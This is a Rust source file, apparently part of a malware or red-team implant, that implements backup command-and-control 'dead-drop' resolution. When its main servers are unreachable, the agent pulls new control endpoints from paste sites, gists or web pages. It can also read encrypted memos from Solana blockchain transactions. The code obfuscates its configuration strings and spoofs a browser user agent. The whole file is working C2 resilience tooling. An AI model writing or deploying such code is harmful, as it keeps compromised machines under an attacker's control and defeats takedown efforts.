// src/agent/deaddrop.rs
//
// Backup-C2 dead-drop resolver . When the primary C2 and every embedded
// fallback endpoint are dead, the agent re-resolves fresh endpoints from
// public infrastructure and feeds them to the FallbackManager.
//
// Two resolvers implement the DeadDropResolver trait:
// - GenericHttpsResolver: GET one or more dead-drop URLs (paste bins,
// gists, static pages, ...), parse a JSON or line-based candidate list.
// - SolanaResolver (cargo feature dep-solana): read encrypted memos from
// Solana transactions via a hand-rolled JSON-RPC client (no solana-sdk
// dependency); memo key = AES-256-GCM with SHA-256(token), matching the
// OverLord reference layout.
//
// Re-resolution cadence: config.dead_drop.refresh_secs (default 1800), and
// HTTP fetch retry/backoff via BackoffPolicy (env-tunable, see .env.example).

use std::time::Duration;

use crate::common::{C2Config, DeadDropConfig, TransportProtocol};
use crate::common::FallbackEndpoint;
use crate::strcrypt_rt;
use strcrypt::aes_str;

/// A source of backup C2 endpoint candidates.
pub trait DeadDropResolver: Send + Sync {
    /// Fetch candidate endpoints. Errors are swallowed into an empty list:
    /// a dead drop that is down must never crash the agent loop.
    fn fetch_candidates(&self) -> Vec<FallbackEndpoint>;
}

/// Build the resolver for the effective config, or None when dead-drop
/// re-resolution is not configured. Env override: RCM_DEAD_DROP_URLS
/// (comma-separated) forces a generic HTTPS resolver.
pub fn resolver_from_config(config: &C2Config) -> Option<Box<dyn DeadDropResolver>> {
    // Runtime env override for the common HTTPS case.
    if let Ok(urls) = std::env::var(aes_str!("RCM_DEAD_DROP_URLS")) {
        let urls: Vec<String> = urls.split(',').map(|s| s.trim().to_string())
            .filter(|s| s.starts_with("http")).collect();
        if !urls.is_empty() {
            return Some(Box::new(GenericHttpsResolver::new(urls, BackoffPolicy::from_env())));
        }
    }
    let dd = config.dead_drop.as_ref()?;
    match dd.kind.as_str() {
        "https" => {
            if dd.urls.is_empty() { return None; }
            Some(Box::new(GenericHttpsResolver::new(dd.urls.clone(), BackoffPolicy::from_env())))
        }
        #[cfg(feature = "dep-solana")]
        "solana" => {
            if dd.account.is_empty() || dd.urls.is_empty() { return None; }
            Some(Box::new(SolanaResolver::new(dd.urls.clone(), &dd.account, &dd.token, BackoffPolicy::from_env())))
        }
        _ => None,
    }
}

// ── Retry / backoff policy ───────────────────────────────────────────────

/// Bounded retry with linear backoff. All knobs are env-overridable
/// (RCM_DEAD_DROP_RETRIES, RCM_DEAD_DROP_TIMEOUT_MS, RCM_DEAD_DROP_BACKOFF_MS)
/// so operators can tune dead-drop behavior without rebuilding.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct BackoffPolicy {
    /// Max attempts per dead-drop URL.
    pub retries: u32,
    /// Per-request timeout.
    pub timeout_ms: u64,
    /// Sleep between attempts, multiplied by the attempt index.
    pub backoff_ms: u64,
}

impl Default for BackoffPolicy {
    fn default() -> Self {
        Self { retries: 3, timeout_ms: 10_000, backoff_ms: 1_000 }
    }
}

impl BackoffPolicy {
    pub fn from_env() -> Self {
        let mut p = Self::default();
        if let Ok(v) = std::env::var(aes_str!("RCM_DEAD_DROP_RETRIES")) {
            if let Ok(n) = v.parse() { p.retries = n; }
        }
        if let Ok(v) = std::env::var(aes_str!("RCM_DEAD_DROP_TIMEOUT_MS")) {
            if let Ok(n) = v.parse() { p.timeout_ms = n; }
        }
        if let Ok(v) = std::env::var(aes_str!("RCM_DEAD_DROP_BACKOFF_MS")) {
            if let Ok(n) = v.parse() { p.backoff_ms = n; }
        }
        p
    }

    /// Delay before attempt `attempt` (1-based): attempt 1 runs immediately.
    pub fn delay_for(&self, attempt: u32) -> Duration {
        Duration::from_millis(self.backoff_ms.saturating_mul(attempt.saturating_sub(1) as u64))
    }
}

// ── Candidate parsing ────────────────────────────────────────────────────

/// Parse a dead-drop body into fallback endpoints. Accepts two shapes:
/// JSON: {"endpoints":[{"host":"1.2.3.4","port":443},{"url":"wss://h:443"}]}
/// or a bare list ["host:port", "wss://host:port", ...]
/// lines: one candidate per line, host:port or scheme://host:port
/// `default_transport` is used for host:port candidates without a scheme.
pub fn parse_candidates(body: &str, default_transport: &TransportProtocol) -> Vec<FallbackEndpoint> {
    let mut out = Vec::new();
    let trimmed = body.trim();

    if trimmed.starts_with('{') || trimmed.starts_with('[') {
        if let Ok(v) = serde_json::from_str::<serde_json::Value>(trimmed) {
            collect_json_candidates(&v, default_transport, &mut out);
            if !out.is_empty() {
                return dedup(out);
            }
        }
    }

    for line in trimmed.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(ep) = parse_candidate_token(line, default_transport) {
            out.push(ep);
        }
    }
    dedup(out)
}

fn collect_json_candidates(v: &serde_json::Value, default_transport: &TransportProtocol, out: &mut Vec<FallbackEndpoint>) {
    match v {
        serde_json::Value::Object(map) => {
            // Structured endpoint object.
            if let (Some(h), Some(p)) = (map.get("host").and_then(|x| x.as_str()),
                                         map.get("port").and_then(|x| x.as_u64())) {
                let transport = map.get("transport").and_then(|x| x.as_str())
                    .map(transport_from_name)
                    // transport_from_name yields Option<TransportProtocol>;
                    // an absent key defaults to the drop transports.
                    .unwrap_or_else(|| Some(default_transport.clone()));
                if let Some(t) = transport {
                    out.push(endpoint(h.to_string(), p as u16, t));
                }
            } else if let Some(u) = map.get("url").and_then(|x| x.as_str()) {
                if let Some(ep) = parse_candidate_token(u, default_transport) {
                    out.push(ep);
                }
            }
            // {"endpoints": [...]} wrapper.
            if let Some(list) = map.get("endpoints") {
                collect_json_candidates(list, default_transport, out);
            }
        }
        serde_json::Value::Array(items) => {
            for item in items {
                match item {
                    serde_json::Value::String(s) => {
                        if let Some(ep) = parse_candidate_token(s, default_transport) {
                            out.push(ep);
                        }
                    }
                    other => collect_json_candidates(other, default_transport, out),
                }
            }
        }
        _ => {}
    }
}

/// Transport name used in dead-drop JSON: tls|tcp|http|https|wss.
pub fn transport_from_name(name: &str) -> Option<TransportProtocol> {
    match name {
        "tls" => Some(TransportProtocol::Tls),
        "tcp" => Some(TransportProtocol::TcpPlain),
        "http" => Some(TransportProtocol::Http),
        "https" => Some(TransportProtocol::Https),
        "wss" => Some(TransportProtocol::Wss),
        _ => None,
    }
}

/// Parse one candidate token: scheme://host:port or host:port.
fn parse_candidate_token(token: &str, default_transport: &TransportProtocol) -> Option<FallbackEndpoint> {
    let (transport, rest) = if let Some(idx) = token.find("://") {
        (transport_from_name(&token[..idx])?, &token[idx + 3..])
    } else {
        (default_transport.clone(), token)
    };
    let rest = rest.split('/').next().unwrap_or(rest);
    let (host, port) = rest.rsplit_once(':')?;
    let port: u16 = port.parse().ok()?;
    if host.is_empty() || port == 0 {
        return None;
    }
    Some(endpoint(host.to_string(), port, transport))
}

fn dedup(eps: Vec<FallbackEndpoint>) -> Vec<FallbackEndpoint> {
    let mut seen = std::collections::HashSet::new();
    eps.into_iter()
        .filter(|e| seen.insert((e.host.clone(), e.port)))
        .collect()
}

/// Build a fallback endpoint for a dead-drop candidate. Resolved endpoints
/// are tried after the embedded fallback list (high priority number) and die
/// fast (2 failures) so a poisoned drop cannot wedge the agent.
fn endpoint(host: String, port: u16, transport: TransportProtocol) -> FallbackEndpoint {
    FallbackEndpoint {
        host,
        port,
        transport,
        profile: None,
        proxy: None,
        priority: 1000,
        weight: 1,
        max_failures: 2,
    }
}

// ── Generic HTTPS dead drop ──────────────────────────────────────────────

/// Fetches candidate lists from plain HTTPS dead-drop URLs.
pub struct GenericHttpsResolver {
    urls: Vec<String>,
    policy: BackoffPolicy,
}

impl GenericHttpsResolver {
    pub fn new(urls: Vec<String>, policy: BackoffPolicy) -> Self {
        Self { urls, policy }
    }

    fn fetch_one(&self, url: &str) -> Result<String, String> {
        let client = reqwest::blocking::Client::builder()
            .timeout(Duration::from_millis(self.policy.timeout_ms))
            .user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
            .build()
            .map_err(|e| e.to_string())?;
        let resp = client.get(url).send().map_err(|e| e.to_string())?;
        if !resp.status().is_success() {
            return Err(format!("http {}", resp.status()));
        }
        resp.text().map_err(|e| e.to_string())
    }
}

impl DeadDropResolver for GenericHttpsResolver {
    fn fetch_candidates(&self) -> Vec<FallbackEndpoint> {
        for url in &self.urls {
            for attempt in 1..=self.policy.retries.max(1) {
                if attempt > 1 {
                    std::thread::sleep(self.policy.delay_for(attempt));
                }
                match self.fetch_one(url) {
                    Ok(body) => {
                        let eps = parse_candidates(&body, &TransportProtocol::Wss);
                        if !eps.is_empty() {
                            return eps;
                        }
                        break; // valid response, no candidates: next URL
                    }
                    Err(_) => continue, // retry with backoff
                }
            }
        }
        Vec::new()
    }
}

// ── Solana dead drop (feature dep-solana) ────────────────────────────────
//
// Layout mirrors the OverLord reference: watch an address, take the newest
// transactions carrying a Memo program entry, AES-256-GCM-decrypt the memo
// with key = SHA-256(token), parse the cleartext as a URL list.
// Implemented against the plain JSON-RPC HTTP API (getSignaturesForAddress,
// getTransaction) with reqwest - no solana-sdk dependency.

#[cfg(feature = "dep-solana")]
mod solana {
    use super::*;
    use aes_gcm::{aead::{Aead, KeyInit}, Aes256Gcm, Nonce};
    use sha2::{Digest, Sha256};

    /// Memo program id (both v1 and v2 share the base58 prefix "Memo").
    const MEMO_PROGRAM_PREFIX: &str = "Memo";

    pub struct SolanaResolver {
        rpcs: Vec<String>,
        address: String,
        token: String,
        policy: BackoffPolicy,
    }

    impl SolanaResolver {
        pub fn new(rpcs: Vec<String>, address: &str, token: &str, policy: BackoffPolicy) -> Self {
            Self { rpcs, address: address.to_string(), token: token.to_string(), policy }
        }

        fn rpc_call(&self, rpc: &str, method: &str, params: serde_json::Value) -> Result<serde_json::Value, String> {
            let client = reqwest::blocking::Client::builder()
                .timeout(Duration::from_millis(self.policy.timeout_ms))
                .build()
                .map_err(|e| e.to_string())?;
            let body = serde_json::json!({
                "jsonrpc": "2.0", "id": 1, "method": method, "params": params,
            });
            let resp: serde_json::Value = client.post(rpc).json(&body).send()
                .map_err(|e| e.to_string())?
                .json().map_err(|e| e.to_string())?;
            resp.get("result").cloned().ok_or_else(|| "rpc error".to_string())
        }

        /// Newest-first signatures for the watched address.
        fn fetch_signatures(&self, rpc: &str) -> Vec<String> {
            let result = self.rpc_call(rpc, "getSignaturesForAddress",
                serde_json::json!([self.address, {"limit": 20}]));
            match result {
                Ok(serde_json::Value::Array(items)) => items.iter()
                    .filter_map(|i| i.get("signature").and_then(|s| s.as_str()).map(String::from))
                    .collect(),
                _ => Vec::new(),
            }
        }

        /// Extract memo program data (base58) from a transaction.
        fn fetch_memo(&self, rpc: &str, signature: &str) -> Option<String> {
            let tx = self.rpc_call(rpc, "getTransaction",
                serde_json::json!([signature, {"encoding": "json", "maxSupportedTransactionVersion": 0}])).ok()?;
            let msg = tx.get("transaction")?.get("message")?;
            let keys = msg.get("accountKeys")?.as_array()?;
            let instructions = msg.get("instructions")?.as_array()?;
            for ix in instructions {
                let pid_idx = ix.get("programIdIndex")?.as_u64()? as usize;
                let program = keys.get(pid_idx)?.as_str()?;
                if program.starts_with(MEMO_PROGRAM_PREFIX) {
                    if let Some(data) = ix.get("data").and_then(|d| d.as_str()) {
                        return Some(data.to_string());
                    }
                }
            }
            None
        }

        fn decrypt_memo(&self, data_b58: &str) -> Option<String> {
            let raw = b58_decode(data_b58)?;
            if raw.len() < 12 + 16 {
                return None;
            }
            let key = Sha256::digest(self.token.as_bytes());
            let cipher = Aes256Gcm::new_from_slice(&key).ok()?;
            let (iv, ct) = raw.split_at(12);
            let plain = cipher.decrypt(Nonce::from_slice(iv), ct).ok()?;
            String::from_utf8(plain).ok()
        }
    }

    impl DeadDropResolver for SolanaResolver {
        fn fetch_candidates(&self) -> Vec<FallbackEndpoint> {
            for rpc in &self.rpcs {
                let sigs = self.fetch_signatures(rpc);
                for sig in sigs {
                    if let Some(memo_b58) = self.fetch_memo(rpc, &sig) {
                        if let Some(clear) = self.decrypt_memo(&memo_b58) {
                            let eps = parse_candidates(&clear, &TransportProtocol::Wss);
                            if !eps.is_empty() {
                                return eps;
                            }
                        }
                    }
                }
            }
            Vec::new()
        }
    }

    /// Minimal base58 decoder (Bitcoin alphabet) - enough for Solana memo data.
    pub fn b58_decode(s: &str) -> Option<Vec<u8>> {
        const ALPHABET: &[u8; 58] = b"123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
        let mut out: Vec<u8> = Vec::with_capacity(s.len() * 3 / 4);
        for ch in s.bytes() {
            let val = ALPHABET.iter().position(|&c| c == ch)? as u32;
            let mut carry = val;
            for byte in out.iter_mut().rev() {
                let v = (*byte as u32) * 58 + carry;
                *byte = (v & 0xff) as u8;
                carry = v >> 8;
            }
            while carry > 0 {
                out.insert(0, (carry & 0xff) as u8);
                carry >>= 8;
            }
        }
        // Leading '1's are leading zero bytes.
        let leading = s.bytes().take_while(|&b| b == b'1').count();
        let mut result = vec![0u8; leading];
        result.extend_from_slice(&out);
        Some(result)
    }
}

#[cfg(feature = "dep-solana")]
pub use solana::{SolanaResolver, b58_decode};

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_line_candidates() {
        let body = "# comment\nwss://cdn1.example.com:443\n1.2.3.4:8443\nhttps://c2.example.com:443/api\nnot-a-candidate\n";
        let eps = parse_candidates(body, &TransportProtocol::Tls);
        assert_eq!(eps.len(), 3);
        assert_eq!(eps[0].host, "cdn1.example.com");
        assert_eq!(eps[0].port, 443);
        assert_eq!(eps[0].transport, TransportProtocol::Wss);
        assert_eq!(eps[1].host, "1.2.3.4");
        assert_eq!(eps[1].transport, TransportProtocol::Tls); // default transport
        assert_eq!(eps[2].transport, TransportProtocol::Https);
    }

    #[test]
    fn test_parse_json_candidates() {
        let body = r#"{"endpoints":[{"host":"10.0.0.1","port":443,"transport":"wss"},{"url":"tls://10.0.0.2:8443"}]}"#;
        let eps = parse_candidates(body, &TransportProtocol::Tls);
        assert_eq!(eps.len(), 2);
        assert_eq!(eps[0].transport, TransportProtocol::Wss);
        assert_eq!(eps[1].host, "10.0.0.2");
        assert_eq!(eps[1].port, 8443);

        // Bare string list also parses.
        let body = r#"["wss://a.example:443","b.example:4443"]"#;
        let eps = parse_candidates(body, &TransportProtocol::Tls);
        assert_eq!(eps.len(), 2);
        assert_eq!(eps[1].transport, TransportProtocol::Tls);

        // Dedup by host:port.
        let body = "wss://a.example:443\nwss://a.example:443\n";
        assert_eq!(parse_candidates(body, &TransportProtocol::Tls).len(), 1);
    }

    #[test]
    fn test_backoff_policy_shape() {
        let p = BackoffPolicy { retries: 3, timeout_ms: 100, backoff_ms: 500 };
        assert_eq!(p.delay_for(1), Duration::from_millis(0));
        assert_eq!(p.delay_for(2), Duration::from_millis(500));
        assert_eq!(p.delay_for(3), Duration::from_millis(1000));
        assert_ne!(p, BackoffPolicy::default());
    }

    #[test]
    fn test_generic_https_resolver_mock() {
        // Minimal mock dead-drop: a raw TcpListener speaking enough HTTP/1.1
        // for the blocking reqwest client.
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let server = std::thread::spawn(move || {
            let (mut sock, _) = listener.accept().unwrap();
            use std::io::{Read, Write};
            let mut buf = [0u8; 2048];
            let _ = sock.read(&mut buf);
            let body = "wss://backup1.example.com:443\n192.0.2.10:8443\n";
            let resp = format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}", body.len(), body);
            sock.write_all(resp.as_bytes()).unwrap();
        });
        let url = format!("http://127.0.0.1:{}/drop", port);
        let resolver = GenericHttpsResolver::new(vec![url], BackoffPolicy { retries: 1, timeout_ms: 3000, backoff_ms: 0 });
        let eps = resolver.fetch_candidates();
        server.join().unwrap();
        assert_eq!(eps.len(), 2);
        assert_eq!(eps[0].host, "backup1.example.com");
        assert_eq!(eps[1].port, 8443);
    }

    #[test]
    fn test_generic_https_resolver_failure_empty() {
        // Nothing listens on this port: resolver must return empty, not panic.
        let resolver = GenericHttpsResolver::new(
            vec!["http://127.0.0.1:1/none".to_string()],
            BackoffPolicy { retries: 2, timeout_ms: 500, backoff_ms: 0 });
        assert!(resolver.fetch_candidates().is_empty());
    }
}
